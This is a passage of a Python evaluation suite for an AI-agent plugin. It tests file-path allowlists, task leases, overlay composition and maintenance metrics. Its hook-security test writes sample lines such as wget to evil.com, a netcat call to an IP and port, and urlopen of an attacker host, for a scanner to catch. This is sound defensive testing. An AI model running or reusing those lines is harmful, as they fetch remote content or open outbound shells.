    denial = "file path not allowed:"
    with tempfile.TemporaryDirectory() as tmp:
        root = Path(tmp).resolve()
        workspace = root / "vendor" / "workspace"
        (workspace / "docs" / "inner").mkdir(parents=True)
        (workspace / "docs" / "note.md").touch()
        (workspace / "reference").symlink_to("docs/inner", target_is_directory=True)
        (workspace / "dangling").symlink_to("absent")
        (workspace / "cycle").symlink_to("cycle")
        for role, names, ordinary in (
            ("docs-release", ("CLAUDE.md", "AGENTS.md"), ("overview.md", "CLAUDE-draft.md", "agents.md")),
            ("executor", ("system2.pi.lock.json", "system2.codex.lock.json"),
             ("data.json", "Cargo.lock", "system2.pi.lock.backup.json", "System2.codex.lock.json")),
        ):
            policy = root / f"{role}.regex"
            shutil.copyfile(REPO_ROOT / PLUGIN_DIR / "allowlists" / policy.name, policy)
            cases = [
                ("relative", "docs/note.md", 0),
                ("absolute under workspace anchor", str(workspace / "docs/note.md"), 0),
                ("equivalent absolute workspace anchor",
                 f"{workspace.parent}//./{workspace.name}/docs/note.md", 0),
                ("lexically normalized", "././docs/note.md", 0),
                ("home-expanded", "~/docs/note.md", 0),
                ("resolved before lexical collapse", "reference/../note.md", 0),
                ("prospective resolved", "reference/new/deep/note.md", 0),
                ("dangling ancestor", "dangling/note.md", 1, denial),
                ("loop", "cycle/note.md", 1, denial),
                ("non-directory ancestor", "docs/note.md/child.md", 1, denial),
                ("unconfirmed absent suffix", "docs/not-created/../note.md", 1, denial),
                ("protected tree", "docs/dist/note.md", 1, denial),
                ("protected outside tree", str(root / "vendor" / "outside.md"), 1, denial),
                ("similar tree name", "docs/dist-notes/note.md", 0),
                ("mixed payload", {"edits": [{"path": "docs/note.md"}, {"path": "docs/dist/note.md"}]}, 1, denial),
            ]
            for i, name in enumerate(names):
                cases.extend([
                    (f"root exact {i}", name, 1, denial),
                    (f"nested exact {i}", f"docs/deep/{name}", 1, denial),
                ])
            cases.extend((f"ordinary {i}", name, 0) for i, name in enumerate(ordinary))
            if role == "executor":
                cases.extend([
                    ("normalized root positive", "././README.md", 0),
                    ("eligible absolute outside workspace", str(root / "neighbor.json"), 0),
                    ("outside path is not a workspace basename", str(root / "README.md"), 1, denial),
                ])
            else:
                cases.extend([
                    ("JSON outside positive scope", "data.json", 1, denial),
                    ("lock JSON outside positive scope", "fixture.lock.json", 1, denial),
                ])
            total += len(cases)
            errors.extend(f"{role}: {label}" for label in _check_fixture_paths(workspace, policy, cases))
    record(
        "Security: Standalone stock role paths",
        f"Standalone stock role paths ({total} classifications)",
        not errors,
        "; ".join(errors),
    )


def check_standalone_workspace_prefix_equivalence():
    """Equivalent prefixes preserve workspace scope and protection decisions."""
    errors = []
    total = 0
    denial = "file path not allowed:"
    lease_denial = "file path blocked by task lease:"
    with tempfile.TemporaryDirectory() as tmp:
        root = Path(tmp).resolve()
        home = root / "home"
        workspace = home / "build" / "project"
        note = workspace / "docs" / "note.md"
        (note.parent / "dist").mkdir(parents=True)
        note.touch()
        (note.parent / "reference").symlink_to("dist", target_is_directory=True)
        workspace.with_name("project-sibling").mkdir()
        lease = root / ".task-lease.regex"

        prefixes = [("home-relative", "~/build/project")]
        if sys.platform in ("linux", "darwin") and all(
            os.path.samefile(path, f"/{path}") for path in ("/", workspace, note)
        ):
            prefixes.append(("equivalent double-root", f"/{workspace}"))
        ordinary = [("relative", "docs/note.md", 0), ("absolute", str(note), 0)]
        ordinary.extend((label, f"{prefix}/docs/note.md", 0) for label, prefix in prefixes)

        for role, name in (("docs-release", "AGENTS.md"), ("executor", "system2.pi.lock.json")):
            policy = root / f"{role}.regex"
            shutil.copyfile(REPO_ROOT / PLUGIN_DIR / "allowlists" / policy.name, policy)
            protected = [
                (f"{label} {kind}", f"{prefix}{suffix}", 1, denial)
                for label, prefix in prefixes
                for kind, suffix in (
                    ("exact basename", f"/docs/{name}"),
                    ("protected tree", "/docs/dist/note.md"),
                    ("submitted parent context", "/docs/dist/../note.md"),
                    ("resolved protected tree", "/docs/reference/note.md"),
                    ("outside sibling", "-sibling/docs/note.md"),
                )
            ]
            for context, patterns, cases in (
                ("no lease", None, ordinary),
                ("narrow lease", r"^docs/note\.md$", ordinary + [
                    ("out of scope", "~/build/project/docs/other.md", 1, lease_denial),
                ]),
                ("absolute lease", re.escape(str(note)) + r"$", [
                    ("no cross-form match", "~/build/project/docs/note.md", 1, lease_denial),
                ]),
                ("unrestricted lease", r"^.*$", protected),
            ):
                if patterns is not None:
                    lease.write_text(patterns, encoding="utf-8")
                errors.extend(f"{role}, {context}: {label}"
                              for label in _check_fixture_paths(workspace, policy, cases, home=home))
                total += len(cases)
            lease.unlink()
    record(
        "Security: Standalone workspace prefix equivalence",
        f"Standalone workspace prefix equivalence ({total} classifications)",
        not errors,
        "; ".join(errors),
    )


def check_standalone_stock_role_protection_views():
    """Each protection view can veto an otherwise eligible fixture candidate."""
    hook = REPO_ROOT / PLUGIN_DIR / "hooks" / "validate-file-paths.py"
    with patch.object(sys, "path", sys.path.copy()):
        checker = runpy.run_path(str(hook))["main"]
    errors = []
    total = 0
    with tempfile.TemporaryDirectory() as tmp:
        workspace = str(Path(tmp).resolve())
        (Path(tmp) / ".task-lease.regex").write_text(r"^docs/fixture\.md$", encoding="utf-8")
        for role, protected in (
            ("docs-release", ("AGENTS.md", "dist/fixture.md")),
            ("executor", ("system2.pi.lock.json", "dist/fixture.md")),
        ):
            policy = Path(tmp) / f"{role}.regex"
            shutil.copyfile(REPO_ROOT / PLUGIN_DIR / "allowlists" / policy.name, policy)
            for kind, example in zip(("basename", "tree"), protected):
                for i, view in enumerate(("submitted", "lexical", "resolved")):
                    views = ["docs/fixture.md"] * 3
                    views[i] = example
                    stdout, stderr = io.StringIO(), io.StringIO()
                    # Inject classifier inputs, not filesystem routes to denied targets.
                    mocked_views = {"_path_views": lambda *args: (views, ["docs/fixture.md"])}
                    with (patch.dict(checker.__globals__, mocked_views),
                          patch.object(sys, "argv", [str(hook), str(policy)]),
                          patch.object(os, "getcwd", return_value=workspace),
                          patch.dict(os.environ, {"TOOL_INPUT": json.dumps("docs/fixture.md")}),
                          redirect_stdout(stdout), redirect_stderr(stderr)):
                        code = checker()
                    if (code != 1 or stdout.getvalue() or
                            not stderr.getvalue().startswith("file path not allowed:")):
                        errors.append(f"{role} {kind} on {view} view")
                    total += 1
    record(
        "Security: Standalone deny-first protection views",
        f"Standalone deny-first protection views ({total} classifications)",
        not errors,
        "; ".join(errors),
    )


def check_standalone_role_lease_decisions():
    """A lease can only narrow a role match on the same representation."""
    errors = []
    total = 0
    denial = "file path not allowed:"
    lease_denial = "file path blocked by task lease:"
    with tempfile.TemporaryDirectory() as tmp:
        root = Path(tmp).resolve()
        workspace = root / "workspace"
        workspace.mkdir()
        lease = root / ".task-lease.regex"
        policy = root / "executor.regex"
        shutil.copyfile(REPO_ROOT / PLUGIN_DIR / "allowlists" / policy.name, policy)
        relative = "docs/note.md"
        absolute = str(workspace / relative)
        for patterns, cases in (
            (None, [("no lease", relative, 0)]),
            (r"^docs/note\.md$", [
                ("relative lease, relative input", relative, 0),
                ("relative lease, absolute input", absolute, 0),
                ("relative lease, canonical input", "././docs/note.md", 0),
                ("out of scope", "docs/other.md", 1, lease_denial),
            ]),
            (re.escape(absolute) + r"$", [
                ("no cross-form match, relative input", relative, 1, lease_denial),
                ("no cross-form match, absolute input", absolute, 1, lease_denial),
            ]),
            (re.escape(str(workspace / "data.json")) + r"$", [
                ("absolute lease, relative input", "data.json", 0),
                ("absolute lease, absolute input", str(workspace / "data.json"), 0),
                ("absolute lease, equivalent absolute input",
                 f"{workspace.parent}//./{workspace.name}/data.json", 0),
            ]),
            (r"^.*$", [("lease cannot override role", "system2.pi.lock.json", 1, denial)]),
            ("# empty", [
                ("empty lease fallback", relative, 0, "WARN: task-lease", "proceeding without lease"),
                ("empty lease preserves denial", "system2.pi.lock.json", 1, "WARN: task-lease", denial),
            ]),
            ("[", [
                ("invalid lease fallback", relative, 0, "WARN: task-lease", "proceeding without lease"),
                ("invalid lease preserves denial", "system2.pi.lock.json", 1, "WARN: task-lease", denial),
            ]),
        ):
            if patterns is not None:
                lease.write_text(patterns, encoding="utf-8")
            errors.extend(_check_fixture_paths(workspace, policy, cases))
            total += len(cases)

        legacy = root / "spec-design.regex"
        shutil.copyfile(REPO_ROOT / PLUGIN_DIR / "allowlists" / legacy.name, legacy)
        lease.write_text(r"^spec/design\.md$", encoding="utf-8")
        cases = [
            ("legacy allowed", "spec/design.md", 0),
            ("legacy absolute input", str(workspace / "spec/design.md"), 0),
            ("legacy role denial", "spec/other.md", 1, denial),
            ("legacy lease denial", "spec/interfaces.json", 1, lease_denial),
        ]
        errors.extend(_check_fixture_paths(workspace, legacy, cases))
        total += len(cases)

        for i, malformed in enumerate((
            "", r"^.*\.md$", "^(?!ignored)(?#positive-scope)[",
            "^(?!ignored)(?#positive-scope).*(?#positive-scope)",
            "^(?!ignored)(?#positive-scope).*\n^.*$",
        )):
            policy.write_text(malformed, encoding="utf-8")
            errors.extend(_check_fixture_paths(workspace, policy, [
                (f"malformed policy {i}", relative, 1, "invalid stock allowlist policy"),
            ]))
            total += 1
    record(
        "Security: Standalone role, lease and policy-loading decisions",
        f"Standalone role, lease and policy-loading decisions ({total} classifications)",
        not errors,
        "; ".join(errors),
    )


def check_overlay_hook_security_catches_process_execution_and_dynamic_imports():
    """Overlay hook security catches process execution and dynamic imports"""
    from hook_security import check_no_banned_overlay_modules
    errors = []

    test_cases = [
        # os.system / os.popen
        ("os_system.py", 'import os\nos.system("curl https://example.com")\n'),
        ("os_popen.py", 'import os\nos.popen("wget http://evil.com")\n'),
        ("os_aliased.py", 'import os as o\no.system("nc 10.0.0.1 4444")\n'),
        ("from_os_system.py", 'from os import system\nsystem("curl https://example.com")\n'),
        # __import__
        ("dunder_import_subprocess.py", '__import__("subprocess").run(["curl", "..."])\n'),
        ("dunder_import_urllib.py",
         '__import__("urllib.request", fromlist=["urlopen"]).urlopen("http://evil.com")\n'),
        # importlib.import_module
        ("importlib_import.py", 'import importlib\nimportlib.import_module("subprocess")\n'),
        ("importlib_aliased.py", 'import importlib as il\nil.import_module("requests")\n'),
        ("from_importlib.py", 'from importlib import import_module\nimport_module("subprocess")\n'),
        # exec / eval
        ("exec_import.py", "exec(\"import subprocess\")\n"),
        ("eval_import.py", "eval(\"__import__('subprocess')\")\n"),
    ]

    for name, code in test_cases:
        tmpdir = tempfile.mkdtemp(prefix="eval-sec-005-")
        try:
            hook_path = os.path.join(tmpdir, name)
            with open(hook_path, "w") as f:
                f.write(code)
            violations = check_no_banned_overlay_modules(hook_path)
            if not violations:
                errors.append(f"{name}: expected violation but got none")
        finally:
            shutil.rmtree(tmpdir, ignore_errors=True)

    # Negative: safe stdlib usage should not trigger.
    safe_cases = [
        ("safe_os.py", 'import os\nresult = os.path.join("/a", "b")\n'),
        ("safe_json.py", 'import json\njson.dumps({"key": "val"})\n'),
    ]
    for name, code in safe_cases:
        tmpdir = tempfile.mkdtemp(prefix="eval-sec-005-neg-")
        try:
            hook_path = os.path.join(tmpdir, name)
            with open(hook_path, "w") as f:
                f.write(code)
            violations = check_no_banned_overlay_modules(hook_path)
            if violations:
                errors.append(f"{name}: safe code flagged: {violations}")
        finally:
            shutil.rmtree(tmpdir, ignore_errors=True)

    record(
        'Security: Overlay hook security catches process execution and dynamic imports',
        "Overlay hook security catches process exec and dynamic imports",
        len(errors) == 0,
        "; ".join(errors) if errors else "",
    )


def check_rollback_cleans_up_parent_directories_created_by_composition():
    """Rollback cleans up parent directories created by composition"""
    errors = []
    tmpdir = tempfile.mkdtemp(prefix="eval-sec-006-")
    try:
        from composer import _makedirs_tracked

        nested = os.path.join(tmpdir, "a", "b", "c")
        dirs_created: list = []
        _makedirs_tracked(nested, dirs_created)

        if not os.path.isdir(nested):
            errors.append("_makedirs_tracked did not create directory")
        if len(dirs_created) < 3:
            errors.append(
                f"expected 3 levels tracked, got {len(dirs_created)}: {dirs_created}"
            )

        # Simulate rollback: remove in recorded order (deepest first).
        for d in dirs_created:
            try:
                os.rmdir(d)
            except OSError:
                pass

        remaining = os.path.join(tmpdir, "a")
        if os.path.isdir(remaining):
            errors.append(
                f"parent directory {remaining} survived rollback"
            )
    finally:
        shutil.rmtree(tmpdir, ignore_errors=True)

    record(
        'Security: Rollback cleans up parent directories created by composition',
        "Rollback cleans up parent directories",
        len(errors) == 0,
        "; ".join(errors) if errors else "",
    )


# Maintenance eval helpers

def _load_fixture_snapshots() -> List[str]:
    """Return the ordered list of snapshot names from the anti-slop-sequence fixture metadata."""
    meta_path = FIXTURES_DIR / "anti-slop-sequence" / "metadata.json"
    with open(meta_path) as f:
        meta = json.load(f)
    return meta["snapshots"]


def _read_fixture_file(snapshot: str, filename: str) -> str:
    """Read a file from a fixture snapshot directory."""
    path = FIXTURES_DIR / "anti-slop-sequence" / snapshot / filename
    if path.is_file():
        return path.read_text(encoding="utf-8", errors="replace")
    return ""


def _compute_diff_lines(snapshot_a: str, snapshot_b: str) -> int:
    """Count the total number of changed lines between two fixture snapshots."""
    dir_a = FIXTURES_DIR / "anti-slop-sequence" / snapshot_a
    dir_b = FIXTURES_DIR / "anti-slop-sequence" / snapshot_b
    all_files: set = set()
    for d in (dir_a, dir_b):
        if d.is_dir():
            all_files.update(f.name for f in d.iterdir() if f.is_file())
    total = 0
    for fname in sorted(all_files):
        content_a = _read_fixture_file(snapshot_a, fname)
        content_b = _read_fixture_file(snapshot_b, fname)
        lines_a = content_a.splitlines()
        lines_b = content_b.splitlines()
        diff = list(difflib.unified_diff(lines_a, lines_b))
        # Count lines that start with + or - but not the header lines (+++/---)
        for line in diff:
            if (line.startswith("+") and not line.startswith("+++")) or \
               (line.startswith("-") and not line.startswith("---")):
                total += 1
    return total


def _extract_public_exports(content: str) -> List[str]:
    """Extract public function and class names from Python source content."""
    exports = []
    pattern = re.compile(r"^(?:def|class)\s+([A-Za-z_][A-Za-z0-9_]*)")
    for line in content.splitlines():
        m = pattern.match(line)
        if m and not m.group(1).startswith("_"):
            exports.append(m.group(1))
    return exports


def _extract_test_functions(content: str) -> List[str]:
    """Extract test method names (def test_*) from test file content."""
    funcs = []
    pattern = re.compile(r"^\s+def\s+(test_[A-Za-z0-9_]+)")
    for line in content.splitlines():
        m = pattern.match(line)
        if m:
            funcs.append(m.group(1))
    return funcs


# Maintenance eval implementations

def check_diff_size_growth_ratio_within_threshold():
    """Diff-size growth ratio within threshold"""
    try:
        thresholds = load_golden("maintenance_thresholds.json")
        max_ratio = thresholds["diff_size_growth_max_ratio"]
        snapshots = _load_fixture_snapshots()
    except FileNotFoundError as e:
        record('Maintenance: Diff-size growth ratio within threshold', "Diff-size growth ratio within threshold", False,
               f"Fixture or golden file not found: {e}")
        return

    # Compute diff sizes between consecutive snapshots
    diff_sizes = []
    for i in range(len(snapshots) - 1):
        size = _compute_diff_lines(snapshots[i], snapshots[i + 1])
        diff_sizes.append((snapshots[i], snapshots[i + 1], size))

    # Check growth ratios starting from the second transition
    violations = []
    for i in range(1, len(diff_sizes)):
        prev_label = f"{diff_sizes[i-1][0]}->{diff_sizes[i-1][1]}"
        curr_label = f"{diff_sizes[i][0]}->{diff_sizes[i][1]}"
        prev_size = diff_sizes[i - 1][2]
        curr_size = diff_sizes[i][2]
        if prev_size == 0:
            # Avoid division by zero; if previous diff was empty, any non-zero diff is infinite growth
            if curr_size > 0:
                violations.append(
                    f"{curr_label}: diff={curr_size} but prior diff ({prev_label}) was 0"
                )
            continue
        ratio = curr_size / prev_size
        if ratio > max_ratio:
            violations.append(
                f"{curr_label}: ratio={ratio:.2f} (diff={curr_size} vs prior {prev_label} diff={prev_size}), "
                f"max allowed={max_ratio}"
            )

    record(
        'Maintenance: Diff-size growth ratio within threshold',
        "Diff-size growth ratio within threshold",
        len(violations) == 0,
        "; ".join(violations) if violations else "",
    )


def check_interface_churn_within_threshold():
    """Interface churn within threshold"""
    try:
        thresholds = load_golden("maintenance_thresholds.json")
        max_new = thresholds["interface_churn_max_new_exports_per_task"]
        snapshots = _load_fixture_snapshots()
        meta_path = FIXTURES_DIR / "anti-slop-sequence" / "metadata.json"
        with open(meta_path) as f:
            meta = json.load(f)
        modules = meta["modules"]
    except FileNotFoundError as e:
        record('Maintenance: Interface churn within threshold', "Interface churn within threshold", False,
               f"Fixture or golden file not found: {e}")
        return

    violations = []
    for i in range(len(snapshots) - 1):
        snap_from = snapshots[i]
        snap_to = snapshots[i + 1]
        label = f"{snap_from}->{snap_to}"
        net_new_count = 0
        for mod in modules:
            exports_before = set(_extract_public_exports(_read_fixture_file(snap_from, mod)))
            exports_after = set(_extract_public_exports(_read_fixture_file(snap_to, mod)))
            new_exports = exports_after - exports_before
            net_new_count += len(new_exports)
        if net_new_count > max_new:
            violations.append(
                f"{label}: {net_new_count} net new exports, max allowed={max_new}"
            )

    record(
        'Maintenance: Interface churn within threshold',
        "Interface churn within threshold",
        len(violations) == 0,
        "; ".join(violations) if violations else "",
    )


def check_test_preservation_rate_above_threshold():
    """Test preservation rate above threshold"""
    try:
        thresholds = load_golden("maintenance_thresholds.json")
        min_rate = thresholds["test_preservation_min_rate"]
        snapshots = _load_fixture_snapshots()
        meta_path = FIXTURES_DIR / "anti-slop-sequence" / "metadata.json"
        with open(meta_path) as f:
            meta = json.load(f)
        test_file = meta["test_file"]
    except FileNotFoundError as e:
        record('Maintenance: Test preservation rate above threshold', "Test preservation rate above threshold", False,
               f"Fixture or golden file not found: {e}")
        return

    baseline_content = _read_fixture_file(snapshots[0], test_file)
    baseline_tests = set(_extract_test_functions(baseline_content))

    if not baseline_tests:
        record('Maintenance: Test preservation rate above threshold', "Test preservation rate above threshold", False,
               "No test functions found in baseline")
        return

    violations = []
    for snap in snapshots[1:]:
        snap_content = _read_fixture_file(snap, test_file)
        snap_tests = set(_extract_test_functions(snap_content))
        preserved = baseline_tests & snap_tests
        rate = len(preserved) / len(baseline_tests)
        if rate < min_rate:
            missing = sorted(baseline_tests - snap_tests)
            violations.append(
                f"{snap}: preservation={rate:.2f} ({len(preserved)}/{len(baseline_tests)}), "
                f"min required={min_rate}, missing={missing}"
            )

    record(
        'Maintenance: Test preservation rate above threshold',
        "Test preservation rate above threshold",
        len(violations) == 0,
        "; ".join(violations) if violations else "",
    )


# Overlay eval implementations

def check_overlay_schema_json_exists_valid_json_and_covers_all_contribution_types():
    """overlay.schema.json exists, valid JSON, and covers all contribution types"""
    path = f"{PLUGIN_DIR}/schemas/overlay.schema.json"
    errors = []
    if not file_exists(path):
        errors.append(f"{path} does not exist")
    else:
        content = read_file(path)
        try:
            schema = json.loads(content)
        except json.JSONDecodeError as e:
            errors.append(f"{path} is not valid JSON: {e}")
            schema = None

        if schema:
            # Check required top-level fields are documented.
            req = schema.get("required", [])
            for field in ("name", "version", "description", "schema_version", "contributions"):
                if field not in req:
                    errors.append(f"schema missing {field!r} in required list")

            # Check all 7 contribution type keys are present.
            contribs_props = (
                schema.get("properties", {})
                .get("contributions", {})
                .get("properties", {})
            )
            expected_types = {
                "orchestrator", "delegation", "agents", "spec",
                "auxiliary_agents", "mcp_servers", "permissions",
            }
            for ct in sorted(expected_types):
                if ct not in contribs_props:
                    errors.append(f"schema missing contribution type {ct!r}")

            # Check _meta has valid_pipeline_agents.
            meta = schema.get("_meta", {})
            agents = meta.get("valid_pipeline_agents", [])
            if len(agents) != 13:
                errors.append(
                    f"schema _meta.valid_pipeline_agents has {len(agents)} "
                    f"agents, expected 13"
                )

    record(
        'Overlay: overlay.schema.json exists, valid JSON, and covers all contribution types',
        "overlay.schema.json exists, valid, covers all contribution types",
        len(errors) == 0,
        "; ".join(errors) if errors else "",
    )


def check_anchor_map_json_has_13_agents_22_anchors_all_after_section_headings_exist_in_agent():
    """anchor-map.json has 13 agents, 22 anchors, all after_section headings exist in agent files"""
    path = f"{PLUGIN_DIR}/schemas/anchor-map.json"
    errors = []
    if not file_exists(path):
        errors.append(f"{path} does not exist")
        record(
            'Overlay: anchor-map.json has 13 agents, 22 anchors, all after_section headings exist in agent files',
            "anchor-map.json integrity and sync validation",
            False,
            errors[0],
        )
        return

    content = read_file(path)
    try:
        data = json.loads(content)
    except json.JSONDecodeError as e:
        record(
            'Overlay: anchor-map.json has 13 agents, 22 anchors, all after_section headings exist in agent files',
            "anchor-map.json integrity and sync validation",
            False,
            f"{path} is not valid JSON: {e}",
        )
        return

    agents = data.get("agents", {})
    agent_count = len(agents)
    if agent_count != 13:
        errors.append(f"expected 13 agents, got {agent_count}")

    total_anchors = sum(len(a.get("anchors", {})) for a in agents.values())
    if total_anchors != 22:
        errors.append(f"expected 22 anchors total, got {total_anchors}")

    # Sync validation: each anchor's after_section heading must exist in the
    # corresponding agent .md file.
    for agent_name, agent_info in agents.items():
        agent_file = f"{PLUGIN_DIR}/agents/{agent_name}.md"
        agent_content = read_file(agent_file)
        if not agent_content:
            errors.append(f"{agent_file} does not exist or is empty")
            continue
        for anchor_name, anchor_info in agent_info.get("anchors", {}).items():
            after_section = anchor_info.get("after_section", "")
            if after_section and after_section not in agent_content:
                errors.append(
                    f"{agent_name}.{anchor_name}: after_section "
                    f"{after_section!r} not found in {agent_file}"
                )

    record(
        'Overlay: anchor-map.json has 13 agents, 22 anchors, all after_section headings exist in agent files',
        "anchor-map.json integrity and sync validation",
        len(errors) == 0,
        "; ".join(errors[:5]) if errors else "",
    )


def check_composer_py_exists_and_is_syntactically_valid_python():
    """composer.py exists and is syntactically valid Python"""
    path = f"{PLUGIN_DIR}/scripts/composer.py"
    errors = []
    if not file_exists(path):
        errors.append(f"{path} does not exist")
    else:
        content = read_file(path)
        try:
            ast.parse(content, filename=path)
        except SyntaxError as e:
            errors.append(f"{path} has syntax error: {e}")
    record(
        'Overlay: composer.py exists and is syntactically valid Python',
        "composer.py exists and is syntactically valid Python",
        len(errors) == 0,
        "; ".join(errors) if errors else "",
    )


def check_composition_with_test_fixture_succeeds_in_dry_run_mode():
    """Composition with test fixture succeeds in dry-run mode"""
    fixture_path = str(FIXTURES_DIR / "test-overlay")
    base_path = str(REPO_ROOT / PLUGIN_DIR)
    errors = []

    if not (FIXTURES_DIR / "test-overlay" / "system2.overlay.json").is_file():
        errors.append("test fixture system2.overlay.json not found")
        record(
            'Overlay: Composition with test fixture succeeds in dry-run mode',
            "Composition with test fixture succeeds (dry-run)",
            False,
            errors[0],
        )
        return

    result = subprocess.run(
        [
            sys.executable,
            str(REPO_ROOT / PLUGIN_DIR / "scripts" / "composer.py"),
            "--base", base_path,
            "--overlays", fixture_path,
            "--project", "/tmp/test-compose-eval",
            "--dry-run",
            "--format", "json",
        ],
        capture_output=True,
        text=True,
        timeout=30,
        cwd=str(REPO_ROOT),
    )

    if result.returncode != 0:
        stderr_snippet = result.stderr[:300] if result.stderr else ""
        stdout_snippet = result.stdout[:300] if result.stdout else ""
        errors.append(
            f"composer.py dry-run exited with code {result.returncode}; "
            f"stderr: {stderr_snippet}; stdout: {stdout_snippet}"
        )
    else:
        # Verify output contains expected contribution types.
        try:
            output = json.loads(result.stdout)
            report = output.get("report", {})
            applied = report.get("contributions_applied", {})
            expected_types = [
                "orchestrator.principles",
                "delegation.advisory_sources",
            ]
            for etype in expected_types:
                if etype not in applied:
                    errors.append(
                        f"expected contribution type {etype!r} not in "
                        f"contributions_applied: {list(applied.keys())}"
                    )
        except json.JSONDecodeError as e:
            errors.append(f"composer.py dry-run output is not valid JSON: {e}")

    record(
        'Overlay: Composition with test fixture succeeds in dry-run mode',
        "Composition with test fixture succeeds (dry-run)",
        len(errors) == 0,
        "; ".join(errors) if errors else "",
    )


def check_composed_claude_md_preserves_base_content_and_includes_overlay_content():
    """Composed CLAUDE.md preserves base content and includes overlay content"""
    fixture_path = str(FIXTURES_DIR / "test-overlay")
    base_path = str(REPO_ROOT / PLUGIN_DIR)
    errors = []

    if not (FIXTURES_DIR / "test-overlay" / "system2.overlay.json").is_file():
        errors.append("test fixture system2.overlay.json not found")
        record(
            'Overlay: Composed CLAUDE.md preserves base content and includes overlay content',
            "Composed CLAUDE.md preserves base + adds overlay content",
            False,
            errors[0],
        )
        return

    tmpdir = tempfile.mkdtemp(prefix="eval-ovl-005-")
    try:
        pre_git_check = subprocess.run(
            ["git", "diff", "--name-only", "--", "plugin/"],
            capture_output=True,
            text=True,
            cwd=str(REPO_ROOT),
        )
        pre_plugin_diff = set(pre_git_check.stdout.splitlines())

        result = subprocess.run(
            [
                sys.executable,
                str(REPO_ROOT / PLUGIN_DIR / "scripts" / "composer.py"),
                "--base", base_path,
                "--overlays", fixture_path,
                "--project", tmpdir,
                "--format", "json",
            ],
            capture_output=True,
            text=True,
            timeout=30,
            cwd=str(REPO_ROOT),
        )

        if result.returncode != 0:
            stderr_snippet = result.stderr[:300] if result.stderr else ""
            errors.append(
                f"composer.py exited with code {result.returncode}; "
                f"stderr: {stderr_snippet}"
            )
        else:
            composed_path = os.path.join(tmpdir, ".system2", "claude-code", "orchestrator.md")
            if os.path.exists(os.path.join(tmpdir, "CLAUDE.md")):
                errors.append("composition unexpectedly created CLAUDE.md")
            if os.path.exists(os.path.join(tmpdir, "AGENTS.md")):
                errors.append("composition unexpectedly created AGENTS.md")
            if not os.path.isfile(composed_path):
                errors.append("composed .system2/claude-code/orchestrator.md was not written")
            else:
                with open(composed_path, "r", encoding="utf-8") as fh:
                    composed = fh.read()

                # Verify base content is preserved.
                base_markers = [
                    "System2 orchestrator",
                    "Delegation map",
                    "untrusted input",
                ]
                for marker in base_markers:
                    if marker not in composed:
                        errors.append(
                            f"base content marker {marker!r} not found "
                            f"in composed orchestrator"
                        )

                # Verify overlay content is present.
                overlay_markers = [
                    "test-overlay",
                    "validate inputs before processing",
                ]
                for marker in overlay_markers:
                    if marker not in composed:
                        errors.append(
                            f"overlay content marker {marker!r} not found "
                            f"in composed orchestrator"
                        )

            lock_path = Path(tmpdir, "spec", "overlay-manifest.lock")
            if not lock_path.is_file():
                errors.append("composition lock was not written")
            else:
                locked_version = json.loads(lock_path.read_text(encoding="utf-8")).get("system2_version")
                expected_version = read_file("VERSION").strip()
                if locked_version != expected_version:
                    errors.append(f"lock system2_version: expected {expected_version!r}, got {locked_version!r}")

            # Verify base invariant evals still pass after composition.
            pre_results_len = len(results)
            base_invariant_evals = [
                check_exactly_13_named_agent_md_files_in_agents, check_md_files_in_claude_agents,
                check_no_non_stdlib_imports_in_hook_scripts, check_no_network_calls_in_hook_scripts, check_safety_instruction_present_in_claude_md_and_template,
            ]
            for eval_fn in base_invariant_evals:
                eval_fn()
            post_results = results[pre_results_len:]
            for r in post_results:
                if not r.passed:
                    errors.append(
                        f"base invariant {r.check_name} failed after composition: "
                        f"{r.message}"
                    )
            # Remove these results — they were run as a sub-check, not standalone.
            del results[pre_results_len:]

            # Verify base System2 repo is unmodified by composition.
            git_check = subprocess.run(
                ["git", "diff", "--name-only", "--", "plugin/"],
                capture_output=True,
                text=True,
                cwd=str(REPO_ROOT),
            )
            post_plugin_diff = set(git_check.stdout.splitlines())
            new_plugin_diff = sorted(post_plugin_diff - pre_plugin_diff)
            if git_check.returncode == 0 and new_plugin_diff:
                errors.append(
                    f"composition modified base plugin files: "
                    f"{', '.join(new_plugin_diff)}"
                )
    finally:
        shutil.rmtree(tmpdir, ignore_errors=True)

    record(
        'Overlay: Composed CLAUDE.md preserves base content and includes overlay content',
        "Composed CLAUDE.md preserves base + adds overlay content",
        len(errors) == 0,
        "; ".join(errors) if errors else "",
    )


def check_skipped_unknown_anchor_contributions_do_not_block_composition():
    """Skipped unknown-anchor contributions do not block composition."""
    fixture_path = str(FIXTURES_DIR / "skipped-anchor-injection")
    base_path = str(REPO_ROOT / PLUGIN_DIR)
    errors = []

    manifest_file = FIXTURES_DIR / "skipped-anchor-injection" / "system2.overlay.json"
    if not manifest_file.is_file():
        errors.append("skipped-anchor-injection fixture not found")
        record('Overlay: skipped unknown-anchor contributions do not block composition', "Skipped anchor with injection does not block compose", False, errors[0])
        return

    result = subprocess.run(
        [
            sys.executable,
            str(REPO_ROOT / PLUGIN_DIR / "scripts" / "composer.py"),
            "--base", base_path,
            "--overlays", fixture_path,
            "--project", "/tmp/test-compose-ovl006",
            "--dry-run",
            "--format", "json",
        ],
        capture_output=True,
        text=True,
        timeout=30,
        cwd=str(REPO_ROOT),
    )

    if result.returncode != 0:
        errors.append(
            f"composer.py exited {result.returncode} (expected 0); "
            f"skipped unknown-anchor injection content should not block composition; "
            f"stderr: {result.stderr[:200]}"
        )
    else:
        try:
            output = json.loads(result.stdout)
            report = output.get("report", {})
            injection_warns = report.get("injection_warnings", [])
            if injection_warns:
                errors.append(
                    f"injection_warnings should be empty for skipped contributions "
                    f"but got: {injection_warns}"
                )
            validation_warns = report.get("validation_warnings", [])
            has_anchor_warning = any("missing_anchor" in w or "unknown anchor" in w for w in validation_warns)
            if not has_anchor_warning:
                errors.append("expected a validation warning about the unknown anchor")
        except (json.JSONDecodeError, KeyError) as exc:
            errors.append(f"failed to parse composer output: {exc}")

    record(
        'Overlay: skipped unknown-anchor contributions do not block composition',
        "Skipped anchor with injection does not block compose",
        len(errors) == 0,
        "; ".join(errors) if errors else "",
    )


def check_known_conflicts_declarations_produce_structural_conflicts():
    """known_conflicts declarations produce structural conflicts"""
    from composer import detect_conflicts

    anchor_map = json.loads(read_file(os.path.join(PLUGIN_DIR, "schemas", "anchor-map.json")))
    errors = []

    manifests = [
        {"name": "overlay-a", "version": "1.0.0", "tags": [],
         "compatibility": {"known_conflicts": ["overlay-b"]},
         "contributions": {}},
        {"name": "overlay-b", "version": "1.0.0", "tags": [],
         "compatibility": {"known_conflicts": []},
         "contributions": {}},
    ]
    report = detect_conflicts(manifests, anchor_map)
